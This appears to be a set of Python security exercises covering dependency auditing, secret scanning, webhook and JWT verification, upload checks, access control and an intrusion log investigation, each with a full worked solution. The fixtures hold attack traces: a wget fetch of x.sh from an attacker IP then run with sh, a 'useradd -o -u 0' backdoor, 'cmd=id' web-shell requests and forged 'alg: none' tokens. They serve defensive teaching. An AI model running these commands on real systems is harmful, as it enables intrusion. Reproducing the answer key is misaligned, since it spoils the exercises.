Your own code can be perfect and still ship a vulnerable library. `requirements.txt` pins the project's packages; `advisories.json` lists known vulnerabilities, each with the version that **fixed** it. A pinned version is vulnerable when it is lower than the fixed version.

For each line of `requirements.txt`, in order:

- `name==version` below the fixed version: `VULNERABLE PyYAML 5.3.1: CVE-2020-14343 (fixed in 5.4)`
- anything not pinned with `==` (such as `flask>=2.0`): `UNPINNED flask`
- skip blank lines and `#` comments

Then print a total: `3 vulnerable, 1 unpinned`. Package names match case-insensitively. Compare versions as numbers: as text, `"2.4.0"` looks newer than `"2.31.0"`.

## files

```file requirements.txt
# web front end
PyYAML==5.3.1
requests==2.31.0
Jinja2==3.1.2

flask>=2.0
urllib3==2.0.4
cryptography==41.0.7
```

```file advisories.json
[
  {"package": "pyyaml", "id": "CVE-2020-14343", "fixed": "5.4", "summary": "Arbitrary code execution through full_load and FullLoader"},
  {"package": "requests", "id": "CVE-2023-32681", "fixed": "2.31.0", "summary": "Proxy-Authorization header leaked on HTTPS redirects"},
  {"package": "jinja2", "id": "CVE-2024-22195", "fixed": "3.1.3", "summary": "Cross-site scripting through the xmlattr filter"},
  {"package": "urllib3", "id": "CVE-2023-43804", "fixed": "2.0.6", "summary": "Cookie header kept on cross-origin redirects"},
  {"package": "pillow", "id": "CVE-2023-50447", "fixed": "10.2.0", "summary": "Code execution through PIL.ImageMath.eval"},
  {"package": "cryptography", "id": "CVE-2023-0286", "fixed": "39.0.1", "summary": "Type confusion in X.400 address processing in bundled OpenSSL"}
]
```

```file requirements.txt case=old
requests==2.4.0
Pillow==9.5.0
pillow-heif==0.10.0
cryptography==39.0.1
pyyaml==5.4
```

## starter

```python starter
import json

with open("advisories.json") as f:
    advisories = {a["package"]: a for a in json.load(f)}

def version_tuple(text):
    # "2.31.0" -> (2, 31, 0)
    pass

with open("requirements.txt") as f:
    for line in f:
        line = line.strip()
        # Skip blanks and comments, then check the package.
```

## solution

```python solution
import json

with open("advisories.json") as f:
    advisories = {a["package"]: a for a in json.load(f)}

def version_tuple(text):
    return tuple(int(part) for part in text.split("."))

vulnerable = 0
unpinned = 0
with open("requirements.txt") as f:
    for line in f:
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        if "==" not in line:
            name = line.split(">")[0].split("<")[0].split("~")[0].split("=")[0].strip()
            print(f"UNPINNED {name}")
            unpinned += 1
            continue
        name, version = line.split("==")
        advisory = advisories.get(name.lower())
        if advisory and version_tuple(version) < version_tuple(advisory["fixed"]):
            print(f"VULNERABLE {name} {version}: {advisory['id']} (fixed in {advisory['fixed']})")
            vulnerable += 1

print(f"{vulnerable} vulnerable, {unpinned} unpinned")
```

## hints

- `tuple(int(p) for p in "2.31.0".split("."))` gives `(2, 31, 0)`, and tuples compare item by item, so `(2, 4, 0) < (2, 31, 0)`.
- Look the package up with `name.lower()`; the advisory keys are lower case.
- `pillow-heif` is a different package from `pillow`: match the whole name, not a prefix.
- For an unpinned line, the name is the part before the first `>`, `<`, `~` or `=`.

## debrief

This is what `pip-audit`, `npm audit`, Dependabot and OSV-Scanner do at scale: match exact package names and versions against an advisory database such as OSV. Pinning matters because an unpinned dependency can change under you, including to a hijacked release.

## check

- case main: The project's requirements
- case old: An older project

@@@ level py-21
title: Secret scanner
act: 7
concepts: os.walk(), regular expressions, enumerate()
read: python-regex, vuln-secrets

## brief

Before a repository goes public, scan it for **hard-coded secrets**. Walk every file under `repo/` and check each line against three rules:

| Rule | Pattern idea |
| --- | --- |
| `AWS access key` | `AKIA` followed by 16 upper-case letters or digits |
| `private key` | a `-----BEGIN ... PRIVATE KEY-----` line |
| `hardcoded password` | `password`, `passwd`, `secret` or `api_key` (any case), then `=` or `:`, then a quoted value of at least 8 characters |

Print each finding as `path:line: rule`, sorted by path then line number, and finish with `N findings`. A line matching several rules is reported once per rule, in the table's order.

## files

```file repo/app/config.py
DEBUG = False
AWS_ACCESS_KEY_ID = "AKIAIOSFODNN7EXAMPLE"
DATABASE_PASSWORD = "Sup3rS3cretDBpass"
TIMEOUT = 30
```

```file repo/deploy/keys/deploy_key
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
-----END OPENSSH PRIVATE KEY-----
```

```file repo/README.md
# Billing service
Set the password = "" in your local .env file; never commit it.
api_key: "<your key here>"
```

```file repo/deploy/run.sh
#!/bin/sh
export API_KEY='k7Hs92Lm0QpX'
curl -u admin:hunter2 https://billing.internal/health
```

```file repo/app/settings.yaml case=more
secret: 'short'
Secret: "a-much-longer-secret-value"
token: "this rule does not cover tokens"
```

```file repo/app/aws.txt case=more
keys: AKIA1234567890ABCDEF and AKIAabcdefghijklmnop
```

## starter

```python starter
import os
import re

RULES = [
    ("AWS access key", re.compile(r"")),
    ("private key", re.compile(r"")),
    ("hardcoded password", re.compile(r"")),
]

for root, dirs, files in os.walk("repo"):
    for name in files:
        path = os.path.join(root, name)
        # Read the file line by line and test each rule.
```

## solution

```python solution
import os
import re

RULES = [
    ("AWS access key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("private key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----")),
    ("hardcoded password", re.compile(r"(?i)(password|passwd|secret|api_key)\s*[:=]\s*[\"'][^\"']{8,}[\"']")),
]

findings = []
for root, dirs, files in os.walk("repo"):
    for name in files:
        path = os.path.join(root, name)
        with open(path) as f:
            for number, line in enumerate(f, start=1):
                for rule, pattern in RULES:
                    if pattern.search(line):
                        findings.append((path, number, rule))

for path, number, rule in sorted(findings):
    print(f"{path}:{number}: {rule}")
print(f"{len(findings)} findings")
```

## hints

- `os.walk("repo")` yields `(folder, subfolders, files)` for every folder; join each file name onto its folder.
- `enumerate(f, start=1)` numbers the lines from 1.
- `(?i)` at the start of a pattern makes it case-insensitive. `[\"'][^\"']{8,}[\"']` is a quoted value of 8 or more characters.
- Collect `(path, line, rule)` tuples and sort them at the end; tuples sort by path, then line number. Keep each line's rules in table order.

## debrief

Leaked keys are found by bots within minutes of a push to a public repository. Tools such as gitleaks and trufflehog run rules like these (plus entropy checks) in CI. Note what yours got wrong both ways: it flagged the harmless placeholder in the README (a false positive) and missed `admin:hunter2` in the curl command (a false negative). Scanners reduce risk; secret managers remove it.

## check

- case main: The sample repository
- case more: More files to scan

@@@ level py-22
title: Signed webhooks
act: 7
concepts: hmac, hashlib, constant-time comparison
read: python-hashing, vuln-timing

## brief

Payment and code-hosting services sign each webhook: the header `X-Signature: sha256=<hex>` is an **HMAC-SHA256** of the raw body, keyed with a secret you share with the sender. Anyone can POST to your endpoint, so an unsigned or wrongly signed request must be rejected.

Write `verify(payload, signature)`:

- `payload` is the raw body as bytes; `signature` is the header text
- return `False` unless the header starts with `sha256=`
- compute the expected HMAC with `SECRET` and compare it using `hmac.compare_digest`, never `==`

## starter

```python starter
import hashlib
import hmac

SECRET = b"whsec_breakpoint_demo"

def verify(payload, signature):
    # TODO: check the signature properly
    return True
```

## solution

```python solution
import hashlib
import hmac

SECRET = b"whsec_breakpoint_demo"

def verify(payload, signature):
    if not signature.startswith("sha256="):
        return False
    expected = hmac.new(SECRET, payload, hashlib.sha256).hexdigest()
    return hmac.compare_digest(expected, signature[len("sha256="):])
```

```python tail
body = b'{"event":"payment.succeeded","amount":4200}'
good = "sha256=" + hmac.new(SECRET, body, hashlib.sha256).hexdigest()
print("valid:", verify(body, good))
print("tampered body:", verify(b'{"event":"payment.succeeded","amount":9999}', good))
print("wrong secret:", verify(body, "sha256=" + hmac.new(b"guess", body, hashlib.sha256).hexdigest()))
print("no prefix:", verify(body, good[len("sha256="):]))
print("sha1 prefix:", verify(body, "sha1=" + good[len("sha256="):]))
print("empty:", verify(body, ""))
```

## hints

- `hmac.new(SECRET, payload, hashlib.sha256).hexdigest()` is the expected signature, without the prefix.
- Strip `sha256=` from the header before comparing.
- `hmac.compare_digest(a, b)` takes the same time whether the first or last character differs, so an attacker cannot learn the signature one character at a time.

## debrief

Comparing secrets with `==` stops at the first different character, which leaks timing information (CWE-208). `hmac.compare_digest` and `secrets.compare_digest` exist for exactly this. The other common webhook mistake is verifying a re-serialised JSON body instead of the raw bytes that were signed.

## check

- case main: Valid and invalid signatures
- require /compare_digest/: Compare the signatures with hmac.compare_digest.

@@@ level py-88
title: Is it really a picture?
act: 7
concepts: input validation, magic bytes, allow lists
read: vuln-path-traversal, malware-static

## brief

A website takes profile pictures. Write `check_upload(name, data)`. It returns `"ok"`, or the **first** reason to refuse the file:

1. `bad name` if the name has anything except letters, digits, `-`, `_` and dots, or starts with a dot
2. `bad type` if the last ending is not `.png`, `.jpg` or `.gif`, in any capitals, or if there is **more than one dot**
3. `too big` if there are more than 1000 bytes
4. `not a picture` if the first bytes do not match the ending

The first bytes are `89504e47` in hex for a PNG, `ffd8ff` for a JPG, and `GIF8` as text for a GIF.

## starter

```python starter
import re

STARTS = {
    "png": bytes.fromhex("89504e47"),
    "jpg": bytes.fromhex("ffd8ff"),
    "gif": b"GIF8",
}


def check_upload(name, data):
    if name.endswith(".png"):
        return "ok"
    return "bad type"
```

## solution

```python solution
import re

STARTS = {
    "png": bytes.fromhex("89504e47"),
    "jpg": bytes.fromhex("ffd8ff"),
    "gif": b"GIF8",
}


def check_upload(name, data):
    if not re.fullmatch(r"[A-Za-z0-9_-][A-Za-z0-9._-]*", name):
        return "bad name"
    parts = name.lower().split(".")
    if len(parts) != 2 or parts[1] not in STARTS:
        return "bad type"
    if len(data) > 1000:
        return "too big"
    if not data.startswith(STARTS[parts[1]]):
        return "not a picture"
    return "ok"
```

```python tail
png = bytes.fromhex("89504e470d0a1a0a")
for name, data in [
    ("me.png", png), ("ME.PNG", png), ("cat.gif", b"GIF89a"), ("dog.jpg", png),
    ("../me.png", png), (".png", png), ("me.png\n", png), ("shell.php", b"text"),
    ("me.php.png", png), ("me", png), ("big.png", png * 200), ("me.png", b"#!/bin/sh"),
]:
    print(repr(name), check_upload(name, data))
```

## hints

- `re.fullmatch()` has to match the whole name. With `re.match()` and `$`, a new line at the end would slip past.
- Split the lower-case name at the dots. There must be exactly two parts.
- Keep the checks in the order given, and return as soon as one fails.

## debrief

Each check catches something the others miss. Even so, the safest websites also give the file a **new name** and keep it where the server will never run it.

## check

- case main: Twelve uploads

@@@ level py-89
title: Who may do what?
act: 7
concepts: access control, recursion, deny by default
read: python-recursion, python-dictionaries

## brief

`ROLES` says what each role may do. A role can also **include** other roles, and gets everything they allow. A permission that starts with `!` is refused, and a refusal always wins, wherever it comes from.

Write `can(role, action)`. Return `True` only if the action is allowed and not refused. Unknown roles can do nothing. Two roles may include each other, so do not go round in circles.

## starter

```python starter
ROLES = {
    "reader": {"allow": ["view"], "include": []},
    "editor": {"allow": ["edit"], "include": ["reader"]},
    "trainee": {"allow": ["!delete"], "include": ["editor", "cleaner"]},
    "cleaner": {"allow": ["delete"], "include": ["night"]},
    "night": {"allow": ["lock"], "include": ["cleaner"]},
}


def can(role, action):
    return action in ROLES[role]["allow"]
```

## solution

```python solution
ROLES = {
    "reader": {"allow": ["view"], "include": []},
    "editor": {"allow": ["edit"], "include": ["reader"]},
    "trainee": {"allow": ["!delete"], "include": ["editor", "cleaner"]},
    "cleaner": {"allow": ["delete"], "include": ["night"]},
    "night": {"allow": ["lock"], "include": ["cleaner"]},
}


def permissions(role, seen):
    if role in seen or role not in ROLES:
        return set()
    seen.add(role)
    found = set(ROLES[role]["allow"])
    for other in ROLES[role]["include"]:
        found |= permissions(other, seen)
    return found


def can(role, action):
    found = permissions(role, set())
    return action in found and f"!{action}" not in found
```

```python tail
for role in ["reader", "editor", "trainee", "cleaner", "night", "ghost"]:
    print(role, [action for action in ["view", "edit", "delete", "lock"] if can(role, action)])
```

## hints

- Collect every permission first: the role's own, and those of each role it includes.
- Pass a set of roles you have already visited, and stop when you meet one again.
- At the end, the action must be in the set and `!action` must not be.

## debrief

"Refuse unless allowed" and "a refusal always wins" are the two habits that keep access control safe. Most real mistakes come from roles inside roles that nobody has looked at in years.

## check

- case main: Six roles, one of them unknown

@@@ level py-23
title: Token triage
act: 7
concepts: JWT structure, base64url, HMAC verification
read: python-encoding, vuln-jwt

## brief

A JSON Web Token is `header.payload.signature`, each part base64url-encoded without `=` padding. The header says which algorithm signed it; the payload holds claims such as `sub`, `role` and `exp` (expiry, in Unix seconds).

Check every token in `tokens.txt` and print one verdict per token, numbered from 1:

1. if the header's `alg` is not exactly `HS256`: `REJECT alg=<alg>`
2. if the signature is wrong: `REJECT bad signature`
3. if `exp` is earlier than `NOW`: `REJECT expired`
4. otherwise: `ACCEPT sub=<sub> role=<role>`

The signature is HMAC-SHA256 over the text `header.payload` with `SECRET`, base64url-encoded without padding.

## files

```file tokens.txt
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbmEiLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTk0ODIwMH0.vG1dpw7a5pxr-sN3GMAQfl35iM-LJek_vAEyP1yWIqM
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbmEiLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5NDgyMDB9.
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbmEiLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5NDgyMDB9.lGcrj7VFeFw9mWll3IWvvYEe9l1Y4y8U-ie4lwVImwQ
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJyYWoiLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTkwMDAwMH0.G90tgAEIWWHxEYjJ_ekL2OgSvAOsfJAI-d0fyXPup8A
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJsZWUiLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5OTAwMDB9.pwFWnhgJoWzAhQRpH4j-M4WR_ctQgvDftCa4fTGnSkA
```

```file tokens.txt case=tricky
eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJraW0iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5OTAwMDB9.40lVVKN-GN6tTmdBms1KC_RQEGryJQ3qyFavxl6qEdY
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJraW0iLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTk0NDYwMX0.fNgZ5x3jTgN7z2KICUbyjojez_rzBtCkEtP7CTWZZec
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJraW0iLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTk0NDU5OX0.B2PWyoaUp5YSXIwO8rsDC3KCzIZ4_0eI5oLAyGLPpHA
eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJraW0iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5OTAwMDB9.x
```

## starter

```python starter
import base64
import hashlib
import hmac
import json

SECRET = b"breakpoint-hs256-demo-secret"
NOW = 1741944600  # 14 March 2025, 09:30 UTC

def b64url_decode(part):
    # base64url without padding: add "=" until the length is a multiple of 4
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))

def b64url_encode(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

with open("tokens.txt") as f:
    tokens = [line.strip() for line in f if line.strip()]

for number, token in enumerate(tokens, start=1):
    header_part, payload_part, signature = token.split(".")
    # Decode the header and payload, then apply the rules in order.
```

## solution

```python solution
import base64
import hashlib
import hmac
import json

SECRET = b"breakpoint-hs256-demo-secret"
NOW = 1741944600  # 14 March 2025, 09:30 UTC

def b64url_decode(part):
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))

def b64url_encode(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

def verdict(token):
    header_part, payload_part, signature = token.split(".")
    header = json.loads(b64url_decode(header_part))
    payload = json.loads(b64url_decode(payload_part))
    if header.get("alg") != "HS256":
        return f"REJECT alg={header.get('alg')}"
    signed = f"{header_part}.{payload_part}".encode()
    expected = b64url_encode(hmac.new(SECRET, signed, hashlib.sha256).digest())
    if not hmac.compare_digest(expected, signature):
        return "REJECT bad signature"
    if payload["exp"] < NOW:
        return "REJECT expired"
    return f"ACCEPT sub={payload['sub']} role={payload['role']}"

with open("tokens.txt") as f:
    tokens = [line.strip() for line in f if line.strip()]

for number, token in enumerate(tokens, start=1):
    print(f"token {number}: {verdict(token)}")
```

## hints

- `json.loads(b64url_decode(part))` turns a header or payload into a dictionary.
- Check `alg` first and compare it exactly: `"None"` and `"HS512"` are rejected too, because the server only signs with HS256.
- The signature covers the original text `header_part + "." + payload_part`, not the decoded JSON.
- Print `token N: ...` for each token, numbering from 1.

## debrief

The `alg: none` trick (and its cousin, swapping RS256 for HS256) broke many JWT libraries around 2015: they trusted the token's own header to say how to verify it. The fix is to pin the algorithm on the server, which is what PyJWT's required `algorithms=["HS256"]` argument does. Also note the expiry boundary: `exp` one second after `NOW` is still valid.

## check

- case main: The sample tokens
- case tricky: Other algorithms and expiry edges

@@@ level py-24
title: The long night
act: 7
difficulty: boss
concepts: everything so far
read: python-regex, python-datetime, python-collections

## brief

Something happened overnight on `web01`. You have three logs:

- `auth.log`: SSH logins
- `access.log`: the web server's requests (`ip - - [time] "METHOD path HTTP/1.1" status size`)
- `audit.log`: commands run on the host (`HH:MM:SS user=<name> exe=<command>`)

Build the incident summary:

1. The **attacker** is the IP with the most failed passwords. Count its failures.
2. The **compromised account** is the first account that then logged in successfully (`Accepted password`) **from that IP**; note the time.
3. **Web activity**: count that IP's requests. A request is suspicious when its path contains `/admin`, `cmd=` or `../`. List the suspicious paths in log order.
4. **Commands**: list the audit entries for the compromised account at or after the login time.

```text
Attacker: 203.0.113.77
Failed attempts: 6
Compromised account: deploy at 02:41:17
Web requests: 4 (2 suspicious)
  /admin/backup.zip
  /upload.php?cmd=id
Commands by deploy:
  02:42:03 /usr/bin/wget http://203.0.113.77/x.sh
  02:42:09 /bin/sh x.sh
```

If the attacker never logged in, print `Compromised account: none` and skip the command list. If there are no suspicious paths, print just the count line.

## files

```file auth.log
Mar 14 02:30:01 web01 sshd[3001]: Failed password for root from 203.0.113.77 port 40001 ssh2
Mar 14 02:30:09 web01 sshd[3002]: Failed password for root from 203.0.113.77 port 40002 ssh2
Mar 14 02:31:40 web01 sshd[3005]: Failed password for ana from 10.0.4.20 port 50000 ssh2
Mar 14 02:31:45 web01 sshd[3006]: Accepted password for ana from 10.0.4.20 port 50001 ssh2
Mar 14 02:35:12 web01 sshd[3010]: Failed password for invalid user admin from 203.0.113.77 port 40011 ssh2
Mar 14 02:36:30 web01 sshd[3012]: Failed password for deploy from 203.0.113.77 port 40013 ssh2
Mar 14 02:38:02 web01 sshd[3013]: Failed password for deploy from 198.51.100.23 port 41000 ssh2
Mar 14 02:39:44 web01 sshd[3015]: Failed password for deploy from 203.0.113.77 port 40019 ssh2
Mar 14 02:40:58 web01 sshd[3018]: Failed password for deploy from 203.0.113.77 port 40021 ssh2
Mar 14 02:41:17 web01 sshd[3020]: Accepted password for deploy from 203.0.113.77 port 40022 ssh2
```

```file access.log
10.0.4.20 - - [14/Mar/2025:02:32:10 +0000] "GET /dashboard HTTP/1.1" 200 5120
203.0.113.77 - - [14/Mar/2025:02:28:00 +0000] "GET / HTTP/1.1" 200 1043
203.0.113.77 - - [14/Mar/2025:02:28:05 +0000] "GET /admin/backup.zip HTTP/1.1" 200 4482201
198.51.100.23 - - [14/Mar/2025:02:29:00 +0000] "GET /wp-login.php HTTP/1.1" 404 162
203.0.113.77 - - [14/Mar/2025:02:43:10 +0000] "POST /upload.php HTTP/1.1" 200 88
203.0.113.77 - - [14/Mar/2025:02:43:12 +0000] "GET /upload.php?cmd=id HTTP/1.1" 200 54
```

```file audit.log
02:31:50 user=ana exe=/usr/bin/ls /var/www
02:40:00 user=deploy exe=/usr/bin/git pull
02:42:03 user=deploy exe=/usr/bin/wget http://203.0.113.77/x.sh
02:42:09 user=deploy exe=/bin/sh x.sh
02:42:15 user=root exe=/usr/sbin/useradd -o -u 0 backup
02:44:40 user=ana exe=/usr/bin/vim notes.txt
```

```file auth.log case=failed-attack
Mar 15 01:00:00 web01 sshd[1]: Failed password for root from 198.51.100.99 port 1 ssh2
Mar 15 01:00:05 web01 sshd[2]: Failed password for root from 198.51.100.99 port 2 ssh2
Mar 15 01:00:09 web01 sshd[3]: Failed password for oracle from 198.51.100.99 port 3 ssh2
Mar 15 01:02:00 web01 sshd[4]: Failed password for ana from 10.0.4.20 port 4 ssh2
Mar 15 01:02:05 web01 sshd[5]: Accepted password for ana from 10.0.4.20 port 5 ssh2
```

```file access.log case=failed-attack
198.51.100.99 - - [15/Mar/2025:00:59:00 +0000] "GET /robots.txt HTTP/1.1" 200 120
10.0.4.20 - - [15/Mar/2025:01:03:00 +0000] "GET /admin/ HTTP/1.1" 200 3000
```

```file audit.log case=failed-attack
01:02:10 user=ana exe=/usr/bin/ls
```

## starter

```python starter
import re
from collections import Counter

FAILED = re.compile(r"Failed password for (?:invalid user )?(\S+) from (\S+) port")
ACCEPTED = re.compile(r"^\w{3} +\d+ ([\d:]{8}) .*Accepted password for (\S+) from (\S+) port")
REQUEST = re.compile(r'^(\S+) .*"(\S+) (\S+) [^"]*"')

# 1. Find the attacker: the IP with the most failed passwords.
# 2. Find the first account it logged in to, and when.
# 3. Summarise its web requests.
# 4. List what the compromised account ran after logging in.
```

## solution

```python solution
import re
from collections import Counter

FAILED = re.compile(r"Failed password for (?:invalid user )?(\S+) from (\S+) port")
ACCEPTED = re.compile(r"^\w{3} +\d+ ([\d:]{8}) .*Accepted password for (\S+) from (\S+) port")
REQUEST = re.compile(r'^(\S+) .*"(\S+) (\S+) [^"]*"')

failures = Counter()
logins = []
with open("auth.log") as f:
    for line in f:
        failed = FAILED.search(line)
        if failed:
            failures[failed.group(2)] += 1
        accepted = ACCEPTED.search(line)
        if accepted:
            logins.append(accepted.groups())

attacker, count = failures.most_common(1)[0]
print(f"Attacker: {attacker}")
print(f"Failed attempts: {count}")

account = None
login_time = None
for when, user, ip in logins:
    if ip == attacker:
        account, login_time = user, when
        break

if account:
    print(f"Compromised account: {account} at {login_time}")
else:
    print("Compromised account: none")

requests = 0
suspicious = []
with open("access.log") as f:
    for line in f:
        match = REQUEST.search(line)
        if match and match.group(1) == attacker:
            requests += 1
            path = match.group(3)
            if "/admin" in path or "cmd=" in path or "../" in path:
                suspicious.append(path)

print(f"Web requests: {requests} ({len(suspicious)} suspicious)")
for path in suspicious:
    print(f"  {path}")

if account:
    print(f"Commands by {account}:")
    with open("audit.log") as f:
        for line in f:
            when, user, exe = line.rstrip("\n").split(" ", 2)
            if user == f"user={account}" and when >= login_time:
                print(f"  {when} {exe[len('exe='):]}")
```

## hints

- Use a `Counter` of failures per IP; `most_common(1)[0]` gives the top `(ip, count)`.
- Save every accepted login as `(time, user, ip)` and take the first one whose IP is the attacker's.
- `HH:MM:SS` strings compare correctly as text when both are zero-padded, so `when >= login_time` works.
- Split an audit line with `line.split(" ", 2)` to get the time, `user=...` and `exe=...` parts.

## debrief

That is a full intrusion in six log lines: password guessing, a successful login, a payload download, and a second root account (`useradd -o -u 0`). Correlating several sources by IP and time is exactly what a SIEM does; doing it by hand once makes its alerts much easier to read. Note the `root` line: the backdoor account was created by a different user than the one you were following, which is why investigators widen the search after the first finding.

## check

- case main: The night of the intrusion
- case failed-attack: An attack that did not get in
